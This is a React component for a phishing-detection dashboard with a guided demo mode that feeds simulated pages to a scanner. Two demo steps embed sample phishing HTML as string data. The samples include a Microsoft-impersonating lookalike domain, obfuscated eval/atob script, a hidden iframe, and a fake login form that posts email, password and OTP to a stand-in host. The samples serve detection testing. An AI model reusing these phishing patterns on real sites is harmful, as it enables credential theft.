import { useCallback, useEffect, useMemo, useRef, useState } from "react";
import {
  api,
  type RealtimeStatsResponse,
  type TabTimelineResponse,
} from "./api";

const PRESENTATION_STEPS = [
  {
    id: 1,
    title: "1. Legitimate Website",
    subtitle: "Open an official verified website and confirm Safe status.",
    actionLabel: "Simulate Official Microsoft Portal",
  },
  {
    id: 2,
    title: "2. Phishing Simulation",
    subtitle: "Visit an untrusted domain impersonating Microsoft Security with OCR & JS tricks.",
    actionLabel: "Run Brand + OCR + JS Threat Simulation",
  },
  {
    id: 3,
    title: "3. Inject Fake Login Form",
    subtitle: "Inject dynamic password & OTP fields to observe live risk spike.",
    actionLabel: "Inject Fake Credential Form",
  },
  {
    id: 4,
    title: "4. Real-Time Timeline",
    subtitle: "Inspect chronological state transitions across the session.",
    actionLabel: "Focus Timeline Panel",
  },
  {
    id: 5,
    title: "5. Multi-Modal AI & SHAP",
    subtitle: "Review fused URL, DOM, Visual, Brand, Behavior, Credential scores + SHAP.",
    actionLabel: "Focus AI Explanation",
  },
  {
    id: 6,
    title: "6. Detection Statistics",
    subtitle: "Inspect live throughput, active tabs, and CLIP/DOM cache efficiency.",
    actionLabel: "Refresh Statistics",
  },
] as const;

function renderCanvasScreenshot(headline: string, subtitle: string, accent: string): string {
  const canvas = document.createElement("canvas");
  canvas.width = 640;
  canvas.height = 380;
  const ctx = canvas.getContext("2d");
  if (!ctx) {
    return "";
  }
  ctx.fillStyle = "#f8fafc";
  ctx.fillRect(0, 0, canvas.width, canvas.height);
  ctx.fillStyle = accent;
  ctx.fillRect(0, 0, canvas.width, 54);
  ctx.fillStyle = "#ffffff";
  ctx.font = "bold 20px sans-serif";
  ctx.fillText(headline, 24, 34);
  ctx.fillStyle = "#0f172a";
  ctx.font = "bold 24px sans-serif";
  ctx.fillText(subtitle, 36, 132);
  ctx.strokeStyle = "#cbd5e1";
  ctx.strokeRect(36, 168, 360, 42);
  ctx.strokeRect(36, 224, 360, 42);
  ctx.fillStyle = accent;
  ctx.fillRect(36, 286, 180, 44);
  ctx.fillStyle = "#ffffff";
  ctx.font = "bold 16px sans-serif";
  ctx.fillText("Continue", 92, 314);
  return canvas.toDataURL("image/png");
}

function RiskGauge({ riskScore, verdict }: { riskScore: number; verdict: string }) {
  const pct = Math.round(Math.min(100, Math.max(0, riskScore * 100)));
  const radius = 56;
  const circumference = Math.PI * radius;
  const dashOffset = circumference * (1 - pct / 100);
  const strokeColor =
    verdict === "phishing"
      ? "#d84f61"
      : verdict === "suspicious"
        ? "#d97706"
        : "#15976b";

  return (
    <div className="risk-gauge-wrap">
      <svg viewBox="0 0 140 84" className="risk-gauge-svg" aria-label={`Risk score ${pct}%`}>
        <path
          d="M 14 70 A 56 56 0 0 1 126 70"
          fill="none"
          stroke="#e8edf7"
          strokeWidth="12"
          strokeLinecap="round"
        />
        <path
          d="M 14 70 A 56 56 0 0 1 126 70"
          fill="none"
          stroke={strokeColor}
          strokeWidth="12"
          strokeLinecap="round"
          strokeDasharray={circumference}
          strokeDashoffset={dashOffset}
        />
      </svg>
      <div className="risk-gauge-readout">
        <strong>{pct}%</strong>
        <span>FUSED RISK</span>
      </div>
    </div>
  );
}

export function LiveMonitorView() {
  const [tabs, setTabs] = useState<TabTimelineResponse[]>([]);
  const [stats, setStats] = useState<RealtimeStatsResponse | null>(null);
  const [selectedTabId, setSelectedTabId] = useState<string | null>(null);
  const [livePolling, setLivePolling] = useState(true);
  const [loading, setLoading] = useState(true);
  const [error, setError] = useState("");
  const [presentationMode, setPresentationMode] = useState(false);
  const [stepIndex, setStepIndex] = useState(0);
  const [actionBusy, setActionBusy] = useState(false);

  const timelineSectionRef = useRef<HTMLDivElement | null>(null);
  const xaiSectionRef = useRef<HTMLDivElement | null>(null);
  const statsSectionRef = useRef<HTMLDivElement | null>(null);
  const inFlightRef = useRef(false);
  const mountedRef = useRef(true);

  useEffect(() => {
    mountedRef.current = true;
    return () => {
      mountedRef.current = false;
    };
  }, []);

  const fetchLive = useCallback(async (force = false) => {
    if (inFlightRef.current && !force) {
      return;
    }
    inFlightRef.current = true;
    try {
      const [tabData, statsData] = await Promise.all([
        api.realtimeTimelines(),
        api.realtimeStats(),
      ]);
      if (!mountedRef.current) return;
      setTabs(tabData);
      setStats(statsData);
      setError("");
      setSelectedTabId((current) => {
        if (current && tabData.some((item) => item.tab_id === current)) {
          return current;
        }
        return tabData[0]?.tab_id ?? null;
      });
    } catch (err) {
      if (!mountedRef.current) return;
      setError(err instanceof Error ? err.message : "Failed to load live monitor data.");
    } finally {
      inFlightRef.current = false;
      if (mountedRef.current) {
        setLoading(false);
      }
    }
  }, []);

  useEffect(() => {
    void fetchLive();
  }, [fetchLive]);

  useEffect(() => {
    if (!livePolling) return;
    const timer = window.setInterval(() => {
      void fetchLive();
    }, 2500);
    return () => window.clearInterval(timer);
  }, [fetchLive, livePolling]);

  const activeTab = useMemo(() => {
    if (!tabs.length) return null;
    return tabs.find((item) => item.tab_id === selectedTabId) ?? tabs[0];
  }, [selectedTabId, tabs]);

  const runPresentationAction = async (stepNumber: number) => {
    setActionBusy(true);
    setError("");
    try {
      if (stepNumber === 1) {
        const screenshot = renderCanvasScreenshot(
          "Microsoft Official Account Portal",
          "Welcome to Microsoft Account Overview",
          "#0067b8",
        );
        await api.realtimeScan({
          url: "https://account.microsoft.com/profile",
          title: "Microsoft account | Home",
          html: "<html><head><title>Microsoft account</title></head><body><h1>Microsoft Account</h1><p>Manage your official Microsoft security settings.</p></body></html>",
          screenshot,
          tab_id: "presentation-tab",
          trigger_reason: "initial_load",
          force_rescan: true,
        });
        setSelectedTabId("presentation-tab");
      } else if (stepNumber === 2) {
        const screenshot = renderCanvasScreenshot(
          "Microsoft Security Alert",
          "Verify your account on login-ms-security.xyz",
          "#b91c1c",
        );
        await api.realtimeScan({
          url: "https://login-ms-security.xyz/auth/verify",
          title: "Microsoft Security — Verify your account",
          html: "<html><head><title>Microsoft Security</title></head><body><h1>Verify your account</h1><p>Microsoft Security alert: urgent action required.</p><script>eval(atob('YWxlcnQoMSk='));window.open('https://login-ms-security.xyz/pop');</script><iframe style='display:none' src='https://tracker.invalid'></iframe></body></html>",
          screenshot,
          tab_id: "presentation-tab",
          trigger_reason: "script_injection",
          force_rescan: true,
          dom_telemetry: {
            trigger_reason: "script_injection",
            severity: "high",
            priority: "immediate",
            alerts: ["Suspicious eval()/atob() script and hidden iframe detected"],
            behavior_flags: ["eval() call", "atob() Base64 decode", "hidden iframe (1)"],
            hidden_iframes: 1,
            suspicious_scripts_count: 1,
          },
        });
        setSelectedTabId("presentation-tab");
      } else if (stepNumber === 3) {
        const screenshot = renderCanvasScreenshot(
          "Microsoft Security — Enter Password",
          "Enter Password & OTP Code to Unlock Account",
          "#dc2626",
        );
        await api.realtimeScan({
          url: "https://login-ms-security.xyz/auth/verify",
          title: "Microsoft Security — Sign In",
          html: "<html><head><title>Microsoft Security</title></head><body><h1>Microsoft Security Sign In</h1><form action='https://collect.invalid/steal'><input type='email' name='email' placeholder='Email'/><input type='password' name='password' placeholder='Enter Password'/><input type='text' name='otp' placeholder='One-Time Code'/><button type='submit'>Verify your account</button></form><script>eval(atob('dG9rZW4='));document.addEventListener('keypress',()=>{});</script></body></html>",
          screenshot,
          tab_id: "presentation-tab",
          trigger_reason: "login_form_injected",
          force_rescan: true,
          dom_telemetry: {
            trigger_reason: "login_form_injected",
            severity: "critical",
            priority: "immediate",
            alerts: ["Dynamic credential/payment form injected (email, password, otp)"],
            behavior_flags: ["eval() call", "keypress listener"],
            password_fields: 1,
            credential_inputs: 3,
          },
        });
        setSelectedTabId("presentation-tab");
      } else if (stepNumber === 4) {
        timelineSectionRef.current?.scrollIntoView({ behavior: "smooth", block: "nearest" });
      } else if (stepNumber === 5) {
        xaiSectionRef.current?.scrollIntoView({ behavior: "smooth", block: "nearest" });
      } else if (stepNumber === 6) {
        statsSectionRef.current?.scrollIntoView({ behavior: "smooth", block: "nearest" });
      }
      await fetchLive(true);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Presentation action failed.");
    } finally {
      setActionBusy(false);
    }
  };

  const currentStep = PRESENTATION_STEPS[stepIndex];

  return (
    <div className="monitor-root">
      <section className="panel monitor-toolbar">
        <div className="monitor-toolbar-left">
          <button
            type="button"
            className={`button ${presentationMode ? "button-primary" : "button-secondary"}`}
            onClick={() => setPresentationMode((prev) => !prev)}
          >
            {presentationMode ? "Exit Presentation Mode" : "Presentation Mode"}
          </button>
          <button
            type="button"
            className="button button-secondary"
            onClick={() => setLivePolling((prev) => !prev)}
          >
            {livePolling ? "Live Polling: ON" : "Live Polling: PAUSED"}
          </button>
          <button
            type="button"
            className="button button-secondary"
            onClick={() => void fetchLive()}
          >
            Refresh
          </button>
        </div>

        {stats && (
          <div ref={statsSectionRef} className="monitor-stats-strip">
            <span><strong>{stats.tracked_tabs}</strong> Active Tabs</span>
            <span><strong>{stats.total_scans}</strong> Live Scans</span>
            <span><strong>{stats.visual_hits}</strong> CLIP Cache Hits</span>
            <span><strong>{stats.response_hits}</strong> Response Cache Hits</span>
          </div>
        )}
      </section>

      {presentationMode && (
        <section className="panel presentation-bar">
          <div className="presentation-header">
            <div>
              <span className="eyebrow">GUIDED DEMO SEQUENCE</span>
              <h3>{currentStep.title}</h3>
              <p>{currentStep.subtitle}</p>
            </div>
            <div className="presentation-controls">
              <button
                type="button"
                className="button button-secondary"
                disabled={stepIndex === 0 || actionBusy}
                onClick={() => setStepIndex((idx) => Math.max(0, idx - 1))}
              >
                ← Previous
              </button>
              <button
                type="button"
                className="button button-primary"
                disabled={actionBusy}
                onClick={() => void runPresentationAction(currentStep.id)}
              >
                {actionBusy ? "Running AI Pipeline…" : currentStep.actionLabel}
              </button>
              <button
                type="button"
                className="button button-secondary"
                disabled={stepIndex === PRESENTATION_STEPS.length - 1 || actionBusy}
                onClick={() =>
                  setStepIndex((idx) => Math.min(PRESENTATION_STEPS.length - 1, idx + 1))
                }
              >
                Next →
              </button>
            </div>
          </div>
          <div className="presentation-steps">
            {PRESENTATION_STEPS.map((step, idx) => (
              <button
                key={step.id}
                type="button"
                className={`step-pill ${idx === stepIndex ? "active" : ""}`}
                onClick={() => setStepIndex(idx)}
              >
                {step.title}
              </button>
            ))}
          </div>
        </section>
      )}

      {error && <div className="error-banner">{error}</div>}

      <div className="monitor-grid">
        <aside className="panel monitor-tabs-panel">
          <div className="panel-head-inline">
            <h3>Active Monitored Tabs</h3>
            <span>{tabs.length}</span>
          </div>
          {loading ? (
            <p className="muted-copy">Loading active browser tabs…</p>
          ) : tabs.length === 0 ? (
            <p className="muted-copy">
              Browse any webpage with the Chrome extension active (or launch Presentation Mode) to see live multi-modal telemetry.
            </p>
          ) : (
            <div className="tab-pill-list">
              {tabs.map((tab) => {
                const verdict = tab.latest_prediction || "safe";
                const isSelected = activeTab?.tab_id === tab.tab_id;
                return (
                  <button
                    key={tab.tab_id}
                    type="button"
                    className={`tab-card ${isSelected ? "selected" : ""}`}
                    onClick={() => setSelectedTabId(tab.tab_id)}
                  >
                    <div className="tab-card-top">
                      <span className={`verdict-chip chip-${verdict}`}>{verdict}</span>
                      <span className="tab-scan-count">{tab.scan_count} scans</span>
                    </div>
                    <strong>{tab.title || tab.url || `Tab ${tab.tab_id}`}</strong>
                    <small>{tab.url}</small>
                  </button>
                );
              })}
            </div>
          )}
        </aside>

        <section className="monitor-detail-col">
          {!activeTab ? (
            <div className="panel empty-monitor-card">
              <h3>No active tab selected</h3>
              <p>Open a webpage in Chrome or click <strong>Presentation Mode</strong> above to run a live AI walkthrough.</p>
            </div>
          ) : (
            <>
              <div className="panel monitor-hero">
                <RiskGauge
                  riskScore={activeTab.latest_risk_score ?? 0}
                  verdict={activeTab.latest_prediction || "safe"}
                />
                <div className="monitor-hero-meta">
                  <div className="hero-badges">
                    <span className={`verdict-chip chip-${activeTab.latest_prediction || "safe"}`}>
                      {(activeTab.latest_prediction || "safe").toUpperCase()}
                    </span>
                    <span className="meta-chip">
                      Threat: {(activeTab.latest_threat_level || "low").toUpperCase()}
                    </span>
                    <span className="meta-chip">
                      AI Confidence:{" "}
                      {activeTab.latest_confidence != null
                        ? `${(activeTab.latest_confidence * 100).toFixed(1)}%`
                        : "—"}
                    </span>
                    <span className="meta-chip">
                      Latency: {Math.round(activeTab.latency_ms)} ms
                    </span>
                  </div>
                  <h3>{activeTab.title || "Monitored Webpage"}</h3>
                  <p className="hero-url">{activeTab.url}</p>
                  <div className="brand-intel-strip">
                    <span>
                      <strong>Brand Detected:</strong>{" "}
                      {activeTab.detected_brand || "None"}
                      {activeTab.brand_impersonation ? " (Impersonation!)" : ""}
                    </span>
                    <span>
                      <strong>Visual Similarity (CLIP):</strong>{" "}
                      {`${Math.round((activeTab.visual_similarity_score || 0) * 100)}%`}
                    </span>
                  </div>
                </div>
                {activeTab.screenshot_preview && (
                  <div className="screenshot-preview-box">
                    <img
                      src={activeTab.screenshot_preview}
                      alt={`Screenshot of ${activeTab.title || activeTab.url}`}
                    />
                  </div>
                )}
              </div>

              <div className="monitor-subgrid">
                <div ref={xaiSectionRef} className="panel">
                  <h3>Multi-Modal Fusion &amp; Explainable AI</h3>
                  {activeTab.score_breakdown && (
                    <div className="fusion-bars">
                      {(
                        [
                          ["URL Analysis", activeTab.score_breakdown.url],
                          ["DOM Structure", activeTab.score_breakdown.dom],
                          ["Visual AI (CLIP)", activeTab.score_breakdown.visual],
                          ["Brand Match", activeTab.score_breakdown.brand],
                          ["JS Behavior", activeTab.score_breakdown.behavior],
                          ["Credential Theft", activeTab.score_breakdown.credential],
                        ] as const
                      ).map(([label, val]) => {
                        const pct = Math.round((val || 0) * 100);
                        return (
                          <div key={label} className="fusion-row">
                            <span>{label}</span>
                            <div className="fusion-track">
                              <div
                                className={`fusion-fill ${pct >= 65 ? "high" : pct >= 35 ? "mid" : "low"}`}
                                style={{ width: `${Math.max(3, pct)}%` }}
                              />
                            </div>
                            <strong>{pct}%</strong>
                          </div>
                        );
                      })}
                    </div>
                  )}

                  {activeTab.reasons.length > 0 && (
                    <div className="xai-block">
                      <h4>Top AI Reasons</h4>
                      <ul className="xai-list">
                        {activeTab.reasons.map((reason, idx) => (
                          <li key={`${idx}-${reason}`}>{reason}</li>
                        ))}
                      </ul>
                    </div>
                  )}

                  {activeTab.top_feature_contributions.length > 0 && (
                    <div className="xai-block">
                      <h4>SHAP Feature Contributions</h4>
                      <div className="shap-mini-list">
                        {activeTab.top_feature_contributions.slice(0, 6).map((item, idx) => (
                          <div key={`${idx}-${item.feature}`} className="shap-mini-row">
                            <span>{item.feature.replaceAll("_", " ")}</span>
                            <strong
                              className={
                                item.direction === "toward_phishing"
                                  ? "shap-risk"
                                  : "shap-safe"
                              }
                            >
                              {item.shap_value >= 0 ? "+" : ""}
                              {item.shap_value.toFixed(2)}
                            </strong>
                          </div>
                        ))}
                      </div>
                    </div>
                  )}

                  {activeTab.ocr_text_excerpt && (
                    <div className="xai-block">
                      <h4>OCR &amp; Visible Text</h4>
                      <p className="ocr-excerpt">{activeTab.ocr_text_excerpt}</p>
                    </div>
                  )}
                </div>

                <div ref={timelineSectionRef} className="panel">
                  <div className="panel-head-inline">
                    <h3>Live Threat Timeline</h3>
                    <span>{activeTab.events.length} events</span>
                  </div>
                  <ul className="timeline-feed">
                    {[...activeTab.events].reverse().map((ev, idx) => (
                      <li key={`${ev.timestamp}-${ev.event_type}-${idx}`} className="timeline-feed-row">
                        <span className={`timeline-dot-badge tone-${ev.prediction}`} />
                        <span className="timeline-feed-time">
                          {(() => {
                            const dt = new Date(ev.timestamp);
                            return Number.isNaN(dt.getTime())
                              ? "—"
                              : dt.toLocaleTimeString([], {
                                  hour: "2-digit",
                                  minute: "2-digit",
                                  second: "2-digit",
                                });
                          })()}
                        </span>
                        <span className="timeline-feed-event">
                          {ev.event_type}
                          {typeof ev.risk_score === "number"
                            ? ` (${Math.round(ev.risk_score * 100)}%)`
                            : ""}
                        </span>
                      </li>
                    ))}
                  </ul>
                </div>
              </div>
            </>
          )}
        </section>
      </div>
    </div>
  );
}
